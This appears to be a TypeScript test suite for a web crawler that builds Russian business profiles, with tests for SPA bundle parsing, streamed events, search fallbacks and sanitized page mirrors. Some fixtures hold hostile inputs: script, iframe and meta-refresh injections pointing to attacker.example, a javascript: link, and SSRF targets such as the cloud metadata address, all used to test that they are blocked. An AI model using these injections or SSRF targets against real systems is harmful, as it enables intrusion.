  const SPA_BUNDLE = `(function(){var t="Разработка сайтов и веб-приложений",e="Автоматизация продаж и интеграция с 1С";var n="Внедрение Битрикс24 и amoCRM";var r="SaaS-платформа для автоматизации продаж";var o="ООО «Акк Лаб»";var s="Телефон +7 495 123-45-67";var i="Почта hello@ackk.example";var c="ИНН 7701234567";var u="Москва";var l="Более 100 клиентов";var p="function(){return 1}";var m="className";var g="{opacity:0.5}";var h="\\u0423\\u0441\\u043b\\u0443\\u0433\\u0438";})();`;
  const JS_HEADERS = { 'content-type': 'text/javascript; charset=utf-8' };

  function spaFetch(): { fetch: FetchLike; requested: string[] } {
    const requested: string[] = [];
    const fetch: FetchLike = async (url) => {
      const href = String(url);
      requested.push(href);
      if (href === SPA_SITE) {
        return new Response(SPA_HTML, { headers: { 'content-type': 'text/html; charset=utf-8' } });
      }
      if (href === 'https://spa.example/assets/index-123.js') {
        return new Response(SPA_BUNDLE, { headers: JS_HEADERS });
      }
      return new Response('', { status: 404 });
    };
    return { fetch, requested };
  }

  it('extracts same-site entry bundles and Russian business phrases from minified JS', () => {
    const html = `<!doctype html><html><body><div id="root"></div>
      <script src="/assets/vendor-456.js"></script>
      <script type="module" src="/assets/index-123.js?v=2"></script>
      <script src="https://cdn.other.example/app.js"></script>
      <script src="/assets/app.js"></script></body></html>`;
    expect(extractSpaScriptHrefs(html, SPA_SITE)).toEqual([
      'https://spa.example/assets/index-123.js?v=2',
      'https://spa.example/assets/app.js',
    ]);

    const phrases = extractTextsFromSpaJsBundle(SPA_BUNDLE);
    expect(phrases).toEqual(
      expect.arrayContaining([
        'Разработка сайтов и веб-приложений',
        'Внедрение Битрикс24 и amoCRM',
        'ООО «Акк Лаб»',
        'Телефон +7 495 123-45-67',
        'ИНН 7701234567',
        'Услуги',
      ]),
    );
    expect(phrases.join(' ')).not.toMatch(/function\(|className|opacity|www\.w3\.org/);
  });

  beforeEach(() => {
    resetAuthRepository();
    resetBusinessProfileRepository();
    resetDeepSearchQuotaForTests();
    resetCrawlMirrorQuotaForTests();
    fixtures.fetch = undefined;
  });
  afterEach(() => vi.restoreAllMocks());

  it('rebuilds a Vite/React CSR page from its JS bundle into a styled, block-tagged DOM', async () => {
    const app = createApp();
    const session = await customer(app);
    const { fetch, requested } = spaFetch();
    setCrawlMirrorFetchForTests(fetch);

    const res = await post(
      app,
      '/api/v1/business-profile/me/crawl-mirror',
      { url: SPA_SITE },
      session.token,
    );
    expect(res.status).toBe(200);
    const body = CrawlMirrorResponseSchema.parse(await res.json());

    expect(requested).toContain('https://spa.example/assets/index-123.js');
    expect(body.page).toMatchObject({
      url: SPA_SITE,
      host: 'spa.example',
      protocol: 'https',
      status: 'ok',
      renderMode: 'synthesized_dom',
      title: SPA_TITLE,
    });
    expect(body.page.blocks).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ kind: 'service', text: 'Разработка сайтов и веб-приложений' }),
        expect.objectContaining({ kind: 'stack', text: 'Внедрение Битрикс24 и amoCRM' }),
      ]),
    );
    expect(new Set(body.evidence.map(({ fieldKey }) => fieldKey))).toEqual(
      new Set(['company', 'industry', 'services', 'software', 'scale', 'contacts']),
    );
    const values = (fieldKey: string) =>
      body.evidence.filter((item) => item.fieldKey === fieldKey).map(({ value }) => value);
    expect(values('software').join(' ')).toMatch(/Битрикс24/);
    expect(values('software').join(' ')).toMatch(/amoCRM/);
    expect(values('software').join(' ')).toMatch(/1С/);
    expect(values('contacts').join(' ')).toMatch(/\+7 495 123-45-67/);
    expect(values('contacts').join(' ')).toMatch(/hello@ackk\.example/);
    expect(values('contacts').join(' ')).toMatch(/ИНН 7701234567/);
    expect(values('company').join(' ')).toMatch(/ООО «Акк Лаб»/);

    expect(body.page.sanitizedHtml).toContain('<main data-mirror-synthesized>');
    expect(body.page.sanitizedHtml).toContain(`<h1>${SPA_TITLE}</h1>`);
    expect(body.page.sanitizedHtml).toContain('<table>');
    expect(body.page.sanitizedHtml).toContain('<ul>');
    expect(body.page.sanitizedHtml).toContain('<li');
    expect(body.page.sanitizedHtml).toContain('data-crawl-block-id="');
    expect(body.page.sanitizedHtml).toContain('<a href="https://spa.example/"');
    expect(body.page.sanitizedHtml).toContain('background:#f7f7fb');
    expect(body.page.sanitizedHtml).not.toMatch(/<script|<div id="root"/i);
    for (const evidence of body.evidence) {
      expect(body.page.blocks.find(({ id }) => id === evidence.blockId)).toMatchObject({
        text: evidence.value,
        fieldKey: evidence.fieldKey,
      });
    }
  });

  it('feeds SPA bundle text into the SSE page/evidence stream and the deep-search profile', async () => {
    const app = createApp();
    const session = await customer(app);
    const { fetch, requested } = spaFetch();
    fixtures.fetch = fetch;

    const response = await post(
      app,
      '/api/v1/business-profile/me/enrich/stream',
      { website: SPA_SITE },
      session.token,
    );
    const events = eventsFrom(await response.text());

    expect(requested.filter((url) => url.includes('index-123.js'))).toHaveLength(1);
    const pageEvent = events.find(
      (event): event is Extract<CrawlStreamEvent, { type: 'page' }> => event.type === 'page',
    );
    if (!pageEvent) throw new Error('Missing SPA page event');
    expect(pageEvent.page).toMatchObject({
      host: 'spa.example',
      status: 'ok',
      renderMode: 'synthesized_dom',
      title: SPA_TITLE,
    });
    expect(events.some((event) => event.type === 'fallback')).toBe(false);
    expect(
      events
        .filter((event) => event.type === 'evidence')
        .map((event) => (event.type === 'evidence' ? event.evidence.fieldKey : '')),
    ).toEqual(expect.arrayContaining(['company', 'services', 'software', 'contacts']));

    const ready = events.at(-2);
    if (ready?.type !== 'profile_ready') throw new Error('Missing profile_ready');
    const profile = ready.workspace.profile;
    if (!profile) throw new Error('Missing persisted profile');
    expect(profile.lastDeepSearch).toMatchObject({
      websitePagesRead: 1,
      sourcesChecked: expect.arrayContaining(['website_crawl']),
    });
    expect(profile.activities.value ?? []).toEqual(
      expect.arrayContaining(['Разработка сайтов и веб-приложений']),
    );
    expect(profile.productsAndServices.value ?? []).toEqual(
      expect.arrayContaining(['Автоматизация продаж и интеграция с 1С']),
    );
    expect(profile.businessDescription.value).toContain('Разработка сайтов и автоматизация продаж');
  });

  it('streams a styled website preview for a host that hangs and resets TCP/TLS', async () => {
    const app = createApp();
    const session = await customer(app);
    fixtures.fetch = async () => {
      const error = new Error('read ECONNRESET') as Error & { code?: string };
      error.code = 'ECONNRESET';
      throw error;
    };

    const response = await post(
      app,
      '/api/v1/business-profile/me/enrich/stream',
      { website: 'https://ackk-landing.layero.app/' },
      session.token,
    );
    const events = eventsFrom(await response.text());
    const fallback = events.find(
      (event): event is Extract<CrawlStreamEvent, { type: 'fallback' }> =>
        event.type === 'fallback',
    );
    if (!fallback) throw new Error('Missing fallback website preview');
    expect(fallback.page).toMatchObject({
      protocol: 'https',
      host: 'ackk-landing.layero.app',
      renderMode: 'synthesized_dom',
    });
    expect(fallback.page.title).not.toBe('Ваш запрос');
    expect(fallback.page.sanitizedHtml).toContain('ackk-landing.layero.app');
    expect(events.at(-1)).toEqual({ type: 'done' });
    expect(events.at(-2)?.type).toBe('profile_ready');
  });
});

function post(app: ReturnType<typeof createApp>, path: string, input: unknown, token?: string) {
  return app.request(path, {
    method: 'POST',
    headers: {
      'content-type': 'application/json',
      ...(token ? { authorization: `Bearer ${token}` } : {}),
    },
    body: JSON.stringify(input),
  });
}

async function customer(app: ReturnType<typeof createApp>) {
  const res = await post(app, '/api/v1/auth/register/customer', {
    email: 'preview@example.com',
    password: 'CustomerPass2026!',
    fullName: 'Тестовый заказчик',
    companyName: 'Компания Север',
  });
  expect(res.status).toBe(201);
  const session = AuthSessionResponseSchema.parse(await res.json());
  const profile = await post(
    app,
    '/api/v1/business-profile/onboarding/complete',
    {
      customerTrack: 'knows_problem',
    },
    session.token,
  );
  expect(profile.status).toBe(200);
  return session;
}

function eventsFrom(text: string): CrawlStreamEvent[] {
  return text
    .split('\n')
    .filter((line) => line.startsWith('data: '))
    .map((line) => CrawlStreamEventSchema.parse(JSON.parse(line.slice(6))));
}

describe('business profile SSE', () => {
  const app = createApp();
  beforeEach(() => {
    resetAuthRepository();
    resetBusinessProfileRepository();
    resetDeepSearchQuotaForTests();
    resetCrawlMirrorQuotaForTests();
    fixtures.fetch = undefined;
  });
  afterEach(() => vi.restoreAllMocks());

  it('checks authentication, unsafe URLs, and the existing quota before opening SSE', async () => {
    expect((await post(app, API, { website: SITE })).status).toBe(401);
    const session = await customer(app);
    expect((await post(app, API, { website: 'http://127.0.0.1' }, session.token)).status).toBe(400);
    for (let i = 0; i < config.DEEP_SEARCH_MAX_PER_HOUR; i++)
      assertDeepSearchQuota(session.user.id);
    expect((await post(app, API, { website: SITE }, session.token)).status).toBe(429);
  });

  it('emits framed site data and evidence before synthesis resolves, then persists the workspace', async () => {
    fixtures.fetch = async (url) =>
      String(url) === SITE
        ? new Response(HTML, {
            headers: {
              'content-type': 'text/html',
              'x-frame-options': 'DENY',
              'content-security-policy': "frame-ancestors 'none'",
            },
          })
        : new Response('', { status: 404 });
    const session = await customer(app);
    const ready = Promise.withResolvers<Awaited<ReturnType<typeof llmGateway.complete>>>();
    const synthesis = vi.spyOn(llmGateway, 'complete').mockImplementationOnce(() => ready.promise);
    const res = await post(app, API, { website: SITE }, session.token);
    expect(res.headers.get('content-type')).toBe('text/event-stream');
    const reader = res.body?.getReader();
    if (!reader) throw new Error('Missing SSE body');
    const decoder = new TextDecoder();
    let body = '';
    try {
      while (!body.includes('event: evidence')) {
        const chunk = await reader.read();
        if (chunk.done) throw new Error('SSE closed before evidence');
        body += decoder.decode(chunk.value, { stream: true });
      }
      expect(eventsFrom(body).map(({ type }) => type)).toEqual([
        'status',
        'status',
        'page',
        'evidence',
      ]);
      expect(body).toContain('Складская логистика');
      const pageEvent = eventsFrom(body).find((event) => event.type === 'page');
      if (pageEvent?.type !== 'page') throw new Error('Missing page event');
      expect(pageEvent.page.renderMode).toBe('live_dom');
      expect(pageEvent.page.sanitizedHtml).toContain('<h1>Складская логистика</h1>');
      expect(pageEvent.page.sanitizedHtml).toContain('<base href="https://sever.example/">');
      expect(pageEvent.page.sanitizedHtml).toContain(
        '<a href="https://sever.example/about" rel="noreferrer noopener">О компании</a>',
      );
      expect(pageEvent.page.sanitizedHtml).not.toMatch(/<script|<iframe/i);
      expect(body).not.toContain('profile_ready');
      await vi.waitFor(() => expect(synthesis).toHaveBeenCalledOnce());
      ready.resolve({ content: '{}', model: 'test', provider: 'mock' });

      while (true) {
        const chunk = await reader.read();
        if (chunk.done) break;
        body += decoder.decode(chunk.value, { stream: true });
      }
      const events = eventsFrom(body);
      expect(events.filter(({ type }) => type === 'evidence')).toHaveLength(6);
      expect(events.at(-2)).toMatchObject({
        type: 'profile_ready',
        workspace: { profile: { website: SITE, lastDeepSearch: { websitePagesRead: 1 } } },
      });
      expect(events.at(-1)).toEqual({ type: 'done' });
    } finally {
      ready.resolve({ content: '{}', model: 'test', provider: 'mock' });
      await reader.cancel();
    }
  });

  it('falls back to the real brief when a site returns a block or no URL was supplied', async () => {
    const upstream = vi.fn<FetchLike>(async () => new Response('', { status: 403 }));
    fixtures.fetch = upstream;
    const { token } = await customer(app);
    const brief = {
      problem: 'Распределить заказы по складам',
      businessHint: 'Три филиала',
      document: { filename: 'Логистика.pdf', excerpt: 'Проверять остатки каждый час' },
    };
    const body = await (await post(app, API, { website: SITE, brief }, token)).text();
    expect(eventsFrom(body).map(({ type }) => type)).toEqual([
      'status',
      'fallback',
      'status',
      'profile_ready',
      'done',
    ]);
    expect(eventsFrom(body)[1]).toMatchObject({
      type: 'fallback',
      reason: 'blocked',
      page: {
        protocol: 'https',
        host: 'sever.example',
        renderMode: 'synthesized_dom',
      },
    });
    const fallbackPage = eventsFrom(body)[1];
    if (fallbackPage?.type !== 'fallback') throw new Error('Missing fallback event');
    expect(fallbackPage.page.title).not.toBe('Ваш запрос');
    expect(fallbackPage.page.sanitizedHtml).toContain(brief.document.excerpt);
    expect(body).toContain(brief.document.excerpt);
    upstream.mockClear();
    const noSite = eventsFrom(await (await post(app, API, { website: '', brief }, token)).text());
    expect(noSite[1]).toMatchObject({
      type: 'fallback',
      reason: 'no_website',
      page: { protocol: 'brief', renderMode: 'brief_dom' },
    });
    expect(upstream.mock.calls.some(([url]) => String(url) === SITE)).toBe(false);
  });

  it('stops the crawl when the SSE response is cancelled', async () => {
    const { token } = await customer(app);
    const started = Promise.withResolvers<void>();
    const cancelled = Promise.withResolvers<void>();
    fixtures.fetch = (_url, init) =>
      new Promise((_, reject) => {
        const signal = init?.signal;
        if (!signal) {
          reject(new Error('No crawl signal'));
          return;
        }
        started.resolve();
        signal.addEventListener(
          'abort',
          () => {
            cancelled.resolve();
            reject(signal.reason);
          },
          { once: true },
        );
      });
    const synthesis = vi.spyOn(llmGateway, 'complete');
    const response = await post(app, API, { website: SITE }, token);
    await started.promise;
    await response.body?.cancel();
    await cancelled.promise;
    expect(synthesis).not.toHaveBeenCalled();
    const profile = await app.request('/api/v1/business-profile/me', {
      headers: { authorization: `Bearer ${token}` },
    });
    expect(await profile.json()).toMatchObject({ profile: { website: null } });
  });

  it('delivers a safe terminal error if synthesis fails after progress', async () => {
    const { token } = await customer(app);
    vi.spyOn(llmGateway, 'complete').mockRejectedValueOnce(new Error('private upstream detail'));
    const response = await post(app, API, { website: '', descriptionHint: 'Доставка' }, token);
    const body = await response.text();
    expect(eventsFrom(body).at(-1)).toMatchObject({
      type: 'error',
      error: { code: 'CRAWL_FAILED' },
    });
    expect(body).not.toContain('private upstream detail');
    expect(body).not.toContain('profile_ready');
  });
});

describe('crawl mirror endpoint', () => {
  const app = createApp();
  const MIRROR_SITE = 'https://crawl.example/services';
  const MIRROR_HTML = `<!doctype html><html><head>
    <title>Сервисный центр «Север»</title>
    <meta http-equiv="Content-Security-Policy" content="default-src 'none'">
    <meta http-equiv="refresh" content="0;url=https://attacker.example/">
    <meta property="og:site_name" content="ООО Север Сервис">
    <script type="application/ld+json">{"@type":"Organization","name":"ООО Север Сервис","industry":"Сервис оборудования","telephone":"+7 495 000-00-00"}</script>
    <link rel="stylesheet" href="/site.css">
    </head><body>
    <script>window.alert('leak')</script>
    <iframe src="https://attacker.example/frame"></iframe>
    <h1>Сервисный центр «Север»</h1>
    <p>Ремонтируем промышленное оборудование и поставляем запчасти.</p>
    <a href="/about" onclick="steal()">О компании</a>
    <a href="javascript:alert(1)">Небезопасная ссылка</a>
    <img src="/logo.svg">
    </body></html>`;

  beforeEach(() => {
    resetAuthRepository();
    resetBusinessProfileRepository();
    resetDeepSearchQuotaForTests();
    resetCrawlMirrorQuotaForTests();
    fixtures.fetch = undefined;
  });
  afterEach(() => vi.restoreAllMocks());

  function mirrorFetch(): FetchLike {
    return async (url) => {
      const href = String(url);
      if (href === MIRROR_SITE) {
        return new Response(MIRROR_HTML, { headers: { 'content-type': 'text/html' } });
      }
      if (href === 'https://crawl.example/site.css') {
        return new Response('.mark{background:url(/img/mark.svg)}', {
          headers: { 'content-type': 'text/css' },
        });
      }
      return new Response('', { status: 404 });
    };
  }

  it('authenticates the caller and rejects private, loopback and metadata SSRF targets', async () => {
    expect((await post(app, MIRROR_API, { url: MIRROR_SITE })).status).toBe(401);
    const session = await customer(app);
    for (const url of [
      'http://127.0.0.1/',
      'http://127.0.0.1:5432/',
      'http://169.254.169.254/latest/meta-data/',
      'http://10.0.0.5/',
      'http://192.168.1.10/',
      'http://localhost:3000/',
      'http://[::1]/',
      'http://redis/',
    ]) {
      expect((await post(app, MIRROR_API, { url }, session.token)).status).toBe(400);
    }
  });

  it('returns a sanitized HTML+CSS mirror of any real page', async () => {
    const session = await customer(app);
    fixtures.fetch = mirrorFetch();
    setCrawlMirrorFetchForTests(fixtures.fetch);

    const res = await post(app, MIRROR_API, { url: MIRROR_SITE }, session.token);
    expect(res.status).toBe(200);
    const body = CrawlMirrorResponseSchema.parse(await res.json());

    expect(body.page).toMatchObject({
      url: MIRROR_SITE,
      host: 'crawl.example',
      path: '/services',
      protocol: 'https',
      status: 'ok',
      renderMode: 'live_dom',
    });
    expect(body.page.sanitizedHtml).toContain('<h1>Сервисный центр «Север»</h1>');
    expect(body.page.sanitizedHtml).toContain('<base href="https://crawl.example/services">');
    expect(body.page.sanitizedHtml).toContain('<style data-mirrored-css>');
    expect(body.page.sanitizedHtml).toContain('url(https://crawl.example/img/mark.svg)');
    expect(body.page.sanitizedHtml).toContain('<img src="https://crawl.example/logo.svg">');
    expect(body.page.sanitizedHtml).toContain(
      '<a href="https://crawl.example/about" rel="noreferrer noopener">О компании</a>',
    );
    expect(body.page.sanitizedHtml).not.toMatch(/<script|<iframe|<meta http-equiv/i);
    expect(body.page.sanitizedHtml).not.toContain('javascript:');
    expect(body.page.sanitizedHtml).not.toContain('attacker.example');
    expect(body.evidence.some((item) => item.fieldKey === 'company')).toBe(true);
  });

  it('reports an unavailable upstream page and enforces the mirror rate limit', async () => {
    const session = await customer(app);
    setCrawlMirrorFetchForTests(async () => new Response('', { status: 503 }));
    expect(
      (await post(app, MIRROR_API, { url: 'https://down.example/' }, session.token)).status,
    ).toBe(502);

    resetCrawlMirrorQuotaForTests();
    for (let i = 0; i < CRAWL_MIRROR_MAX_PER_HOUR; i++) {
      assertCrawlMirrorQuota(session.user.id);
    }
    expect((await post(app, MIRROR_API, { url: MIRROR_SITE }, session.token)).status).toBe(429);
  });

  it('returns 502 on TLS/network errors and safely aborts 307 redirect loops', async () => {
    const session = await customer(app);

    // TLS error must return 502 CRAWL_MIRROR_UNAVAILABLE, never 500.
    setCrawlMirrorFetchForTests(async () => {
      const err = new Error('self signed certificate in certificate chain') as Error & {
        code?: string;
      };
      err.code = 'SELF_SIGNED_CERT_IN_CHAIN';
      throw err;
    });
    const tlsRes = await post(
      app,
      MIRROR_API,
      { url: 'https://selfsigned.example/' },
      session.token,
    );
    expect(tlsRes.status).toBe(502);
    expect(await tlsRes.json()).toMatchObject({ error: { code: 'CRAWL_MIRROR_UNAVAILABLE' } });

    // 307 redirect loop (A -> B -> A) must terminate cleanly without hanging or throwing 500.
    let hops = 0;
    setCrawlMirrorFetchForTests(async (url) => {
      hops += 1;
      const target = String(url).includes('/a')
        ? 'https://loop.example/b'
        : 'https://loop.example/a';
      return new Response('', { status: 307, headers: { location: target } });
    });
    const loopRes = await post(app, MIRROR_API, { url: 'https://loop.example/a' }, session.token);
    expect(loopRes.status).toBe(502);
    expect(hops).toBeLessThanOrEqual(3);
  });

  it('decodes windows-1251 HTML and treats title-only SPA pages as status ok (synthesized_dom)', async () => {
    const session = await customer(app);
    // "Склад" and "Логистика" encoded in windows-1251.
    const prefix = new TextEncoder().encode(
      '<!doctype html><html><head><meta charset="windows-1251"><title>',
    );
    const cp1251Sklad = Uint8Array.from([0xd1, 0xea, 0xeb, 0xe0, 0xe4]);
    const middle = new TextEncoder().encode('</title></head><body><h1>');
    const cp1251Logistika = Uint8Array.from([0xcb, 0xee, 0xe3, 0xe8, 0xf1, 0xf2, 0xe8, 0xea, 0xe0]);
    const suffix = new TextEncoder().encode(
      '</h1><p>Warehouse logistics and B2B fulfillment operations across Russia since 2018.</p></body></html>',
    );
    const combined = new Uint8Array(
      prefix.length + cp1251Sklad.length + middle.length + cp1251Logistika.length + suffix.length,
    );
    let offset = 0;
    for (const part of [prefix, cp1251Sklad, middle, cp1251Logistika, suffix]) {
      combined.set(part, offset);
      offset += part.length;
    }

    setCrawlMirrorFetchForTests(
      async () =>
        new Response(combined, {
          status: 200,
          headers: { 'content-type': 'text/html; charset=windows-1251' },
        }),
    );
    const cpRes = await post(app, MIRROR_API, { url: 'https://cp1251.example/' }, session.token);
    expect(cpRes.status).toBe(200);
    const cpBody = CrawlMirrorResponseSchema.parse(await cpRes.json());
    expect(cpBody.page.title).toBe('Склад');
    expect(cpBody.page.blocks).toEqual(
      expect.arrayContaining([expect.objectContaining({ kind: 'hero', text: 'Логистика' })]),
    );
    expect(cpBody.page.sanitizedHtml).toContain('Логистика');

    // SPA page with only <title> and empty <div id="root"></div> must not be marked blocked.
    const titleOnlySpa =
      '<!doctype html><html><head><title>Платформа Север</title></head><body><div id="root"></div><script src="/bundle.js"></script></body></html>';
    const extracted = extractCrawlPreview(titleOnlySpa, new URL('https://spa.example/'));
    expect(extracted.page.status).toBe('ok');
    expect(extracted.page.blocks).toEqual(
      expect.arrayContaining([expect.objectContaining({ kind: 'hero', text: 'Платформа Север' })]),
    );

    setCrawlMirrorFetchForTests(
      async () =>
        new Response(titleOnlySpa, { status: 200, headers: { 'content-type': 'text/html' } }),
    );
    const spaRes = await post(app, MIRROR_API, { url: 'https://spa.example/' }, session.token);
    expect(spaRes.status).toBe(200);
    const spaBody = CrawlMirrorResponseSchema.parse(await spaRes.json());
    expect(spaBody.page).toMatchObject({
      status: 'ok',
      renderMode: 'synthesized_dom',
      title: 'Платформа Север',
    });
  });
});

describe('open-web search and auto-discovery without website URL', () => {
  const app = createApp();
  const BING_HTML = `<!doctype html><html><body><ol id="b_results">
    <li class="b_algo">
      <h2><a href="https://nordlog.example.ru/">НордЛогистик — склад и перевозки</a></h2>
      <div class="b_caption"><p>Оператор складской логистики и фулфилмента для B2B в Санкт-Петербурге.</p></div>
    </li>
    <li class="b_algo">
      <h2><a href="https://www.bing.com/internal">Служебная ссылка Bing</a></h2>
      <div class="b_caption"><p>Не должна попадать в выдачу.</p></div>
    </li>
  </ol></body></html>`;

  const DISCOVERED_PAGE_HTML = `<!doctype html><html><head>
    <title>НордЛогистик</title>
    <meta name="description" content="Складская логистика и доставка сборных грузов для B2B">
  </head><body>
    <h1>НордЛогистик — 3PL оператор</h1>
    <p>Работаем с Битрикс24 и 1С:WMS, обрабатываем более 500 заявок ежедневно.</p>
  </body></html>`;

  beforeEach(() => {
    resetAuthRepository();
    resetBusinessProfileRepository();
    resetDeepSearchQuotaForTests();
    resetCrawlMirrorQuotaForTests();
    fixtures.fetch = undefined;
  });
  afterEach(() => vi.restoreAllMocks());

  it('handles DDG 202 anti-bot cleanly without false web_search source and succeeds on Bing HTML 200', async () => {
    // When Bing is empty/unavailable and DDG returns 202 anomaly, report blocked and omit web_search.
    const blockedFetch: FetchLike = async (url) => {
      const href = String(url);
      if (href.startsWith('https://www.bing.com/search')) {
        return new Response('', { status: 503 });
      }
      if (href.startsWith('https://html.duckduckgo.com/html/')) {
        return new Response(
          '<html><body>Unfortunately, bots use DuckDuckGo anomaly</body></html>',
          {
            status: 202,
            headers: { 'content-type': 'text/html' },
          },
        );
      }
      return new Response('', { status: 404 });
    };

    const blockedOutcome = await searchOpenWeb('НордЛогистик', blockedFetch);
    expect(blockedOutcome).toMatchObject({ status: 'blocked', results: [] });

    const deepBlocked = await runAgenticCompanyDeepSearch(
      { companyName: 'Компания заказчика', descriptionHint: 'Складская логистика и 1С' },
      { fetchImpl: blockedFetch, enableNetwork: true },
    );
    expect(deepBlocked.summary.sourcesChecked).not.toContain('web_search');

    // When Bing returns 200 HTML cards while DDG returns 202, Bing results are parsed cleanly.
    const bingFetch: FetchLike = async (url) => {
      const href = String(url);
      if (href.startsWith('https://www.bing.com/search')) {
        return new Response(BING_HTML, {
          status: 200,
          headers: { 'content-type': 'text/html; charset=utf-8' },
        });
      }
      if (href.startsWith('https://html.duckduckgo.com/html/')) {
        return new Response('Unfortunately, bots use DuckDuckGo', { status: 202 });
      }
      return new Response('', { status: 404 });
    };

    const bingOutcome = await searchOpenWeb('НордЛогистик склад', bingFetch);
    expect(bingOutcome.status).toBe('ok');
    expect(bingOutcome.provider).toBe('bing');
    expect(bingOutcome.results).toHaveLength(1);
    expect(bingOutcome.results[0]).toMatchObject({
      url: 'https://nordlog.example.ru/',
      title: 'НордЛогистик — склад и перевозки',
      source: 'bing',
    });
  }, 15_000);

  it('auto-discovers and crawls a site from search when website URL is empty, or emits synthesized search page', async () => {
    const { token } = await customer(app);

    // Case 1: Bing discovers a public company URL, crawler fetches it and emits live page event.
    fixtures.fetch = async (url) => {
      const href = String(url);
      if (href.startsWith('https://www.bing.com/search')) {
        return new Response(BING_HTML, {
          status: 200,
          headers: { 'content-type': 'text/html; charset=utf-8' },
        });
      }
      if (href === 'https://nordlog.example.ru/') {
        return new Response(DISCOVERED_PAGE_HTML, {
          status: 200,
          headers: { 'content-type': 'text/html; charset=utf-8' },
        });
      }
      return new Response('', { status: 404 });
    };

    const crawledBody = await (
      await post(
        app,
        API,
        { website: '', descriptionHint: 'НордЛогистик автоматизация складских накладных' },
        token,
      )
    ).text();
    const crawledEvents = eventsFrom(crawledBody);
    const pageEvent = crawledEvents.find((event) => event.type === 'page');
    expect(pageEvent).toBeDefined();
    if (pageEvent?.type !== 'page') throw new Error('Expected page event');
    expect(pageEvent.page).toMatchObject({
      host: 'nordlog.example.ru',
      status: 'ok',
    });
    expect(crawledEvents.some((event) => event.type === 'fallback')).toBe(false);
    const readyEvent = crawledEvents.find((event) => event.type === 'profile_ready');
    expect(readyEvent).toMatchObject({
      type: 'profile_ready',
      workspace: {
        profile: {
          lastDeepSearch: {
            sourcesChecked: expect.arrayContaining(['web_search', 'website_crawl']),
            searchSnippetsRead: 1,
            websitePagesRead: 1,
          },
        },
      },
    });

    // Case 2: Discovered site is blocked (403), so crawler emits synthesized_dom page from search results.
    fixtures.fetch = async (url) => {
      const href = String(url);
      if (href.startsWith('https://www.bing.com/search')) {
        return new Response(BING_HTML, {
          status: 200,
          headers: { 'content-type': 'text/html; charset=utf-8' },
        });
      }
      return new Response('', { status: 403 });
    };

    const synthBody = await (
      await post(
        app,
        API,
        { website: '', descriptionHint: 'НордЛогистик складская логистика' },
        token,
      )
    ).text();
    const synthEvents = eventsFrom(synthBody);
    const synthPage = synthEvents.find((event) => event.type === 'page');
    expect(synthPage).toBeDefined();
    if (synthPage?.type !== 'page') throw new Error('Expected synthesized search page event');
    expect(synthPage.page).toMatchObject({
      status: 'ok',
      renderMode: 'synthesized_dom',
    });
    expect(synthPage.page.sanitizedHtml).toContain('НордЛогистик');
    expect(synthEvents.some((event) => event.type === 'fallback')).toBe(false);

    // Case 3: Datacenter IP fallback to official Wikidata P856 + Wikipedia REST API when Bing/DDG return 0/202.
    const wikimediaFetch: FetchLike = async (url) => {
      const href = String(url);
      if (href.startsWith('https://www.bing.com/search')) {
        return new Response('<html><body></body></html>', { status: 200 });
      }
      if (href.startsWith('https://html.duckduckgo.com/html/')) {
        return new Response('Unfortunately, bots use DuckDuckGo', { status: 202 });
      }
      if (href.startsWith('https://www.wikidata.org/w/api.php?action=wbsearchentities')) {
        return new Response(
          JSON.stringify({
            search: [{ id: 'Q4403394', label: 'СКБ Контур', description: 'ИТ-компания' }],
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }
      if (href.startsWith('https://www.wikidata.org/w/api.php?action=wbgetentities')) {
        return new Response(
          JSON.stringify({
            entities: {
              Q4403394: {
                labels: { ru: { value: 'СКБ Контур' } },
                descriptions: { ru: { value: 'Российский разработчик веб-сервисов для бизнеса' } },
                claims: {
                  P856: [{ mainsnak: { datavalue: { value: 'https://nordlog.example.ru/' } } }],
                },
              },
            },
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }
      if (href.startsWith('https://ru.wikipedia.org/w/api.php')) {
        return new Response(JSON.stringify({ query: { search: [] } }), {
          status: 200,
          headers: { 'content-type': 'application/json' },
        });
      }
      return new Response('', { status: 404 });
    };

    const wmOutcome = await searchOpenWeb('СКБ Контур', wikimediaFetch);
    expect(wmOutcome).toMatchObject({
      status: 'ok',
      provider: 'wikimedia',
      results: [
        expect.objectContaining({
          title: 'СКБ Контур',
          url: 'https://nordlog.example.ru/',
          source: 'wikimedia',
        }),
      ],
    });
  });
});

describe('pinned website fetcher', () => {
  it('decompresses gzip and brotli responses before handing them to the crawler', async () => {
    const payload = `<!doctype html><html><head><title>Сжатый сайт</title></head>
      <body><h1>Сжатый сайт</h1><p>Контент после сжатия и полной декомпрессии ответа.</p></body></html>`;
    const gzipBody = gzipSync(payload);
    const brotliBody = brotliCompressSync(payload);
    const server = createServer((request, response) => {
      const brotli = request.url?.startsWith('/br') ?? false;
      response.writeHead(200, {
        'content-type': 'text/html; charset=utf-8',
        'content-encoding': brotli ? 'br' : 'gzip',
      });
      response.end(brotli ? brotliBody : gzipBody);
    });
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    const address = server.address();
    if (!address || typeof address === 'string') throw new Error('Missing server address');
    try {
      for (const path of ['/gzip', '/br']) {
        const response = await fetchPinnedWebsite(
          new URL(`http://127.0.0.1:${address.port}${path}`),
          AbortSignal.timeout(5_000),
          {},
          '127.0.0.1',
        );
        expect(response.status).toBe(200);
        expect(response.headers.get('content-encoding')).toBeNull();
        expect(response.headers.get('content-length')).toBeNull();
        expect(await response.text()).toBe(payload);
      }
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }
  });
});
